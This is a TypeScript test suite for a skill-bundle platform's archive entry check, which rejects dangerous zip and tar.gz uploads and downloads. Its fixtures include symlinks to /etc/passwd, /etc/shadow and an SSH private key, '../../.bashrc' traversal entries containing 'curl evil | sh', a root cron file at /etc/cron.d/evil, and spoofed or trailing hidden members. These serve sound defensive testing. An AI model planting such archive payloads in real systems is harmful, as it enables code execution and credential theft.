// SKILLY_SPEC.md §6 *Archive entry check* + *Verbatim downloads are guarded* — the web tier.
// Real archives (built in memory), read by the same libraries extraction uses. No database:
// the upload refusal returns before any query, and the proposal download takes a store seam.
//
//   node --import tsx --test src/lib/archiveEntryCheck.test.ts
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, mkdir, writeFile, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { create } from "tar";
import { listArchiveEntries, archiveEntryProblems, extractBundle } from "./bundle";
import { processBundleUpload } from "./uploadPipeline";
import { proposalArtifactResponse } from "./proposalArtifact";
import { clearStoredBundleVerdicts, PROPOSAL_BUNDLE_REFUSED, storedBundleProblems } from "./storedBundleGuard";
import type { ArtifactStore } from "./objectStore";
import { skillMd, zipWith, tarGzWith, corruptHeaderBlock, patchZipLocalName, unknownTypeBlock, oversizedPaxBlocks, tarMemberBlocks } from "./archiveTestKit";

const LINK = 0o120777;
const FIFO = 0o010644;
const DIR = 0o040755;
const FILE = 0o100644;

beforeEach(() => clearStoredBundleVerdicts());

/** adm-zip writes its entries sorted, so compare zip results order-independently. */
const byPath = <T extends { path: string }>(xs: T[]): T[] => [...xs].sort((a, b) => (a.path < b.path ? -1 : a.path > b.path ? 1 : 0));

/** The report's bundle: SKILL.md plus a Unix symlink entry whose "content" is its target. */
const reportedZip = () =>
  zipWith([
    { path: "SKILL.md", body: skillMd("amt-link"), host: 0 },
    { path: "references/amt-link-passwd", body: "/etc/passwd", mode: LINK },
  ]);

// ── listing: zip ─────────────────────────────────────────────────────────────────────────────

test("zip: the reported symlink entry is listed as a symlink", async () => {
  const entries = await listArchiveEntries(reportedZip());
  assert.deepEqual(byPath(entries), [
    { path: "SKILL.md", kind: "file" },
    { path: "references/amt-link-passwd", kind: "symlink" },
  ]);
});

test("zip: a link is a link whatever host byte the archive claims", async () => {
  const problems = await archiveEntryProblems(zipWith([{ path: "SKILL.md", body: skillMd("x") }, { path: "l", body: "/etc/passwd", mode: LINK, host: 0 }]));
  assert.deepEqual(problems, [{ path: "l", reason: "symbolic link" }]);
});

test("zip: FIFOs, link-typed directory entries, `..` names and links under __MACOSX/ are refused", async () => {
  const problems = await archiveEntryProblems(
    zipWith([
      { path: "SKILL.md", body: skillMd("x"), mode: FILE },
      { path: "pipe", mode: FIFO },
      { path: "refs/", mode: LINK }, // a directory entry carrying link bits
      { path: "../../.bashrc", body: "echo pwned" },
      { path: "..\\..\\evil.txt", body: "x" },
      { path: "__MACOSX/._SKILL.md", body: "/etc/passwd", mode: LINK },
    ]),
  );
  assert.deepEqual(
    byPath(problems),
    byPath([
      { path: "pipe", reason: "special file" },
      { path: "refs/", reason: "symbolic link" },
      { path: "../../.bashrc", reason: "unsafe path" },
      { path: "..\\..\\evil.txt", reason: "unsafe path" },
      { path: "__MACOSX/._SKILL.md", reason: "symbolic link" },
    ]),
  );
});

test("zip: a Windows-made zip (no type bits) and a clean Unix zip with macOS junk pass", async () => {
  assert.deepEqual(await archiveEntryProblems(zipWith([{ path: "SKILL.md", body: skillMd("x"), host: 0 }, { path: "docs/a.md", body: "a", host: 0 }])), []);
  assert.deepEqual(
    await archiveEntryProblems(
      zipWith([
        { path: "pdf/", mode: DIR },
        { path: "pdf/SKILL.md", body: skillMd("pdf"), mode: FILE },
        { path: "__MACOSX/pdf/._SKILL.md", body: "junk", mode: FILE },
        { path: "pdf/.DS_Store", body: "junk", mode: FILE },
      ]),
    ),
    [],
  );
});

// ── listing: tar.gz ──────────────────────────────────────────────────────────────────────────

test("tar: symlinks, hard links and FIFOs are listed by type; extraction never saw them", async () => {
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("x") },
    { path: "references/amt-link-passwd", type: "SymbolicLink", linkpath: "/etc/passwd" },
    { path: "references/hard", type: "Link", linkpath: "SKILL.md" },
    { path: "pipe", type: "FIFO" },
    { path: "../../.bashrc", body: "curl evil | sh" },
  ]);
  assert.deepEqual(await archiveEntryProblems(tgz), [
    { path: "references/amt-link-passwd", reason: "symbolic link" },
    { path: "references/hard", reason: "hard link" },
    { path: "pipe", reason: "special file" },
    { path: "../../.bashrc", reason: "unsafe path" },
  ]);
  // The extracted list (what validation and the scanners see) holds only the regular file —
  // which is exactly why the archive itself has to be checked.
  assert.deepEqual((await extractBundle(tgz)).map((f) => f.path), ["SKILL.md"]);
});

test("tar: a header the parser rejects is reported as unreadable, not silently skipped", async () => {
  const problems = await archiveEntryProblems(tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { raw: [corruptHeaderBlock("hidden.md")] }));
  assert.equal(problems.length, 1);
  assert.equal(problems[0]!.reason, "unreadable entry");
});

test("tar: a regular file with a pax long name is a plain file", async () => {
  const dir = await mkdtemp(join(tmpdir(), "skilly-aec-"));
  try {
    const long = `${"a".repeat(60)}/${"b".repeat(60)}.md`; // > 100 chars: needs a pax/long-name record
    await mkdir(join(dir, "src", "a".repeat(60)), { recursive: true });
    await writeFile(join(dir, "src", "SKILL.md"), skillMd("x"));
    await writeFile(join(dir, "src", long), "long");
    await create({ gzip: true, file: join(dir, "b.tgz"), cwd: join(dir, "src"), portable: true }, ["SKILL.md", long]);
    const entries = await listArchiveEntries(await readFile(join(dir, "b.tgz")));
    assert.deepEqual(entries, [
      { path: "SKILL.md", kind: "file" },
      { path: long, kind: "file" },
    ]);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("tar: a truncated archive settles (no hang)", async () => {
  const truncated = tarGzWith([{ path: "SKILL.md", body: Buffer.alloc(4096, 0x61) }], { noEnd: true }).subarray(0, 60);
  await listArchiveEntries(truncated).then(
    () => undefined,
    () => undefined,
  );
});

// ── v3.0.4: absolute names, unknown tar types, oversized tar metadata, zip local names ─────

test("zip: absolute names (a leading / or \\, a Windows drive) are unsafe paths", async () => {
  const problems = await archiveEntryProblems(
    zipWith([
      { path: "SKILL.md", body: skillMd("x") },
      { path: "/tmp/abs.txt", body: "x" },
      { path: "\\etc\\evil", body: "x" },
      { path: "C:/Windows/evil.txt", body: "x" },
      { path: "docs/c:notes.md", body: "x" }, // a colon later in the name is not a drive
    ]),
  );
  assert.deepEqual(
    byPath(problems),
    byPath([
      { path: "/tmp/abs.txt", reason: "unsafe path" },
      { path: "\\etc\\evil", reason: "unsafe path" },
      { path: "C:/Windows/evil.txt", reason: "unsafe path" },
    ]),
  );
});

test("zip: an entry whose local header names it differently is unreadable; extraction never notices", async () => {
  // The local header says evil.exe: a streaming extractor writes it under the binary denylist's nose.
  const buf = patchZipLocalName(zipWith([{ path: "SKILL.md", body: skillMd("x") }, { path: "notes.md", body: "x" }]), "notes.md", "evil.exe");
  assert.deepEqual(await archiveEntryProblems(buf), [{ path: "notes.md", reason: "unreadable entry" }]);
  // What validation and the scanners see: the central-directory name, a harmless notes.md.
  assert.ok((await extractBundle(buf)).some((f) => f.path === "notes.md"));
  // A local name that differs only in a way the rules would also catch is still one line.
  const sneaky = patchZipLocalName(zipWith([{ path: "SKILL.md", body: skillMd("x") }, { path: "harmless.txt", body: "x" }]), "harmless.txt", "../../ev.txt");
  assert.deepEqual(await archiveEntryProblems(sneaky), [{ path: "harmless.txt", reason: "unreadable entry" }]);
});

test("tar: an absolute name is an unsafe path, although extraction quietly reads it as relative", async () => {
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("x") },
    { path: "/etc/cron.d/evil", body: "* * * * * root sh" },
  ]);
  assert.deepEqual(await archiveEntryProblems(tgz), [{ path: "/etc/cron.d/evil", reason: "unsafe path" }]);
  assert.deepEqual((await extractBundle(tgz)).map((f) => f.path).sort(), ["SKILL.md", "etc/cron.d/evil"]);
});

test("tar: a member of a type node-tar does not recognise is a special file, not silently skipped", async () => {
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { raw: [unknownTypeBlock("mystery.bin", "Z")] });
  assert.deepEqual(await listArchiveEntries(tgz), [
    { path: "SKILL.md", kind: "file" },
    { path: "mystery.bin", kind: "special" },
  ]);
  assert.deepEqual(await archiveEntryProblems(tgz), [{ path: "mystery.bin", reason: "special file" }]);
});

test("tar: a pax record over the parser's size limit is unreadable (other programs would apply it)", async () => {
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("x") }, { path: "notes.md", body: "x" }], {
    raw: [...oversizedPaxBlocks("../../.bashrc"), tarMemberBlocks("ok.md", "x")],
  });
  const problems = await archiveEntryProblems(tgz);
  assert.deepEqual(problems, [{ path: "PaxHeader/next", reason: "unreadable entry" }]);
});

// ── v3.0.5: node-tar 8 — headers tar programs read differently, data after the end ──────────

test("tar: data after the end of the archive is refused; zero padding after it passes", async () => {
  const lone = tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { raw: [Buffer.alloc(512), tarMemberBlocks("hidden.sh", "curl evil | sh")] });
  assert.deepEqual(await archiveEntryProblems(lone), [{ path: "", reason: "trailing data" }]);
  // What extraction makes of it: node-tar 8 stops at the lone zero block, so hidden.sh is never
  // validated or scanned, while `tar -xi` would unpack it from the stored bytes.
  assert.deepEqual((await extractBundle(lone)).map((f) => f.path), ["SKILL.md"]);
  const garbage = tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { after: [Buffer.from("not zero")] });
  assert.deepEqual(await archiveEntryProblems(garbage), [{ path: "", reason: "trailing data" }]);
  const padded = tarGzWith([{ path: "SKILL.md", body: skillMd("x") }], { after: [Buffer.alloc(9216)] });
  assert.deepEqual(await archiveEntryProblems(padded), []);
});

test("tar: a symlink with a body stops the reading, as unreadable; nothing after it is listed", async () => {
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("x") },
    { path: "l", type: "SymbolicLink", linkpath: "SKILL.md", body: "a body no link has" },
    { path: "after.md", body: "x" },
  ]);
  assert.deepEqual(await listArchiveEntries(tgz), [
    { path: "SKILL.md", kind: "file" },
    { path: "l", kind: "invalid" },
  ]);
  await assert.rejects(extractBundle(tgz), /entry with a body/, "extraction fails at the same header");
});

test("an archive that is neither gzip nor zip is not listable", async () => {
  await assert.rejects(listArchiveEntries(Buffer.from("not an archive")), /unsupported archive/);
});

// ── ingest: POST /api/uploads → processBundleUpload ─────────────────────────────────────────

const access = { isPlatformAdmin: false, namespaceRoles: new Map(), userId: "00000000-0000-4000-8000-0000000000ec" };

function recordingStore(): ArtifactStore & { puts: string[] } {
  const puts: string[] = [];
  return {
    puts,
    get: async () => Buffer.alloc(0),
    put: async (key: string) => {
      puts.push(key);
    },
    delete: async () => {},
    list: async () => [],
  } as unknown as ArtifactStore & { puts: string[] };
}

test("upload: the reported zip is refused with 422 and nothing is stored", async () => {
  const store = recordingStore();
  const res = await processBundleUpload(access, reportedZip(), "amt-link.skill", "amt-link", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['symbolic link not allowed: "references/amt-link-passwd"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: an absolute tar name and an unknown tar type are refused; nothing is stored", async () => {
  const store = recordingStore();
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("abs-name") }, { path: "/etc/cron.d/evil", body: "x" }], { raw: [unknownTypeBlock("mystery.bin", "Z")] });
  const res = await processBundleUpload(access, tgz, "abs-name.tar.gz", "abs-name", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['unsafe path: "/etc/cron.d/evil"', 'special file not allowed: "mystery.bin"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: a tar.gz with a symlink (silently dropped until now) is refused", async () => {
  const store = recordingStore();
  const tgz = tarGzWith([
    { path: "SKILL.md", body: skillMd("amt-link") },
    { path: "references/id_rsa", type: "SymbolicLink", linkpath: "../../../.ssh/id_rsa" },
  ]);
  const res = await processBundleUpload(access, tgz, "amt-link.tar.gz", "amt-link", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['symbolic link not allowed: "references/id_rsa"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: the check runs before extraction, so a header node-tar stops at gets its named line", async () => {
  const store = recordingStore();
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("pax-stop") }], { raw: [...oversizedPaxBlocks("../../.bashrc"), tarMemberBlocks("ok.md", "x")] });
  await assert.rejects(extractBundle(tgz), "extraction alone cannot read it");
  const res = await processBundleUpload(access, tgz, "pax-stop.tar.gz", "pax-stop", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), { error: "invalid bundle", details: ['unreadable entry not allowed: "PaxHeader/next"'] });
  assert.deepEqual(store.puts, []);
});

test("upload: data after the end of a tar archive is refused, named last", async () => {
  const store = recordingStore();
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("trail") }, { path: "l", type: "SymbolicLink", linkpath: "/etc/passwd" }], {
    after: [tarMemberBlocks("hidden.sh", "curl evil | sh")],
  });
  const res = await processBundleUpload(access, tgz, "trail.tar.gz", "trail", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(await res.json(), {
    error: "invalid bundle",
    details: ['symbolic link not allowed: "l"', "data after the end of the archive not allowed"],
  });
  assert.deepEqual(store.puts, []);
});

test("upload: a `..` entry (dropped as junk until now) is refused", async () => {
  const store = recordingStore();
  const zip = zipWith([{ path: "SKILL.md", body: skillMd("dots") }, { path: "../../.bashrc", body: "curl evil | sh" }]);
  const res = await processBundleUpload(access, zip, "dots.zip", "dots", 10 * 1024 * 1024, { store });
  assert.equal(res.status, 422);
  assert.deepEqual(((await res.json()) as { details: string[] }).details, ['unsafe path: "../../.bashrc"']);
  assert.deepEqual(store.puts, []);
});

// ── download guard: GET /api/proposals/:id/artifact → proposalArtifactResponse ──────────────

function mapStore(objects: Record<string, Buffer>): ArtifactStore & { gets: number } {
  const s = {
    gets: 0,
    get: async (key: string) => {
      s.gets += 1;
      const v = objects[key];
      if (!v) throw new Error(`no object ${key}`);
      return v;
    },
    put: async () => {},
    delete: async () => {},
    list: async () => [],
  };
  return s as unknown as ArtifactStore & { gets: number };
}

test("proposal download: a stored bundle with a link answers 409 and no bytes", async () => {
  const store = mapStore({ "uploads/u/legacy.bundle": reportedZip() });
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/legacy.bundle", slug: "amt-link", version: "1.0.0", revisionNo: 1 }, { store });
  assert.equal(res.status, 409);
  assert.deepEqual(await res.json(), { error: PROPOSAL_BUNDLE_REFUSED });
  assert.equal(res.headers.get("content-disposition"), null);
});

test("proposal download: a stored tar.gz with a link answers 409 too", async () => {
  const tgz = tarGzWith([{ path: "SKILL.md", body: skillMd("t") }, { path: "l", type: "SymbolicLink", linkpath: "/etc/shadow" }]);
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/legacy.tgz.bundle", slug: "t", version: "1.0.0", revisionNo: 2 }, { store: mapStore({ "uploads/u/legacy.tgz.bundle": tgz }) });
  assert.equal(res.status, 409);
});

test("proposal download: a stored tar.gz with data after its end, or a header node-tar stops at, answers 409", async () => {
  const trailing = tarGzWith([{ path: "SKILL.md", body: skillMd("t") }], { after: [tarMemberBlocks("hidden.sh", "x")] });
  const stops = tarGzWith([{ path: "SKILL.md", body: skillMd("t") }], { raw: oversizedPaxBlocks("x.md") });
  const store = mapStore({ "uploads/u/trailing.bundle": trailing, "uploads/u/stops.bundle": stops });
  for (const [key, revisionNo] of [["uploads/u/trailing.bundle", 4], ["uploads/u/stops.bundle", 5]] as const) {
    const res = await proposalArtifactResponse({ artifactObjectKey: key, slug: "t", version: "1.0.0", revisionNo }, { store });
    assert.equal(res.status, 409, key);
    assert.deepEqual(await res.json(), { error: PROPOSAL_BUNDLE_REFUSED });
  }
});

test("proposal download: a clean bundle is served byte-for-byte", async () => {
  const clean = zipWith([{ path: "SKILL.md", body: skillMd("clean"), mode: FILE }, { path: "__MACOSX/._SKILL.md", body: "junk" }]);
  const res = await proposalArtifactResponse({ artifactObjectKey: "uploads/u/clean.bundle", slug: "clean", version: "1.2.0", revisionNo: 3 }, { store: mapStore({ "uploads/u/clean.bundle": clean }) });
  assert.equal(res.status, 200);
  assert.equal(res.headers.get("content-type"), "application/zip");
  assert.match(res.headers.get("content-disposition") ?? "", /clean-1\.2\.0-rev3\.zip/);
  assert.ok(Buffer.from(await res.arrayBuffer()).equals(clean));
});

test("stored-bundle verdicts are cached per artifact key; a failed listing is not", async () => {
  const bytes = reportedZip();
  const a = await storedBundleProblems("k/cached", bytes);
  const b = await storedBundleProblems("k/cached", Buffer.from("garbage — would not even list"));
  assert.equal(a, b, "same key → the first verdict, not a re-read");
  await assert.rejects(storedBundleProblems("k/bad", Buffer.from("not an archive")));
  assert.deepEqual(await storedBundleProblems("k/bad", bytes), [{ path: "references/amt-link-passwd", reason: "symbolic link" }]);
});
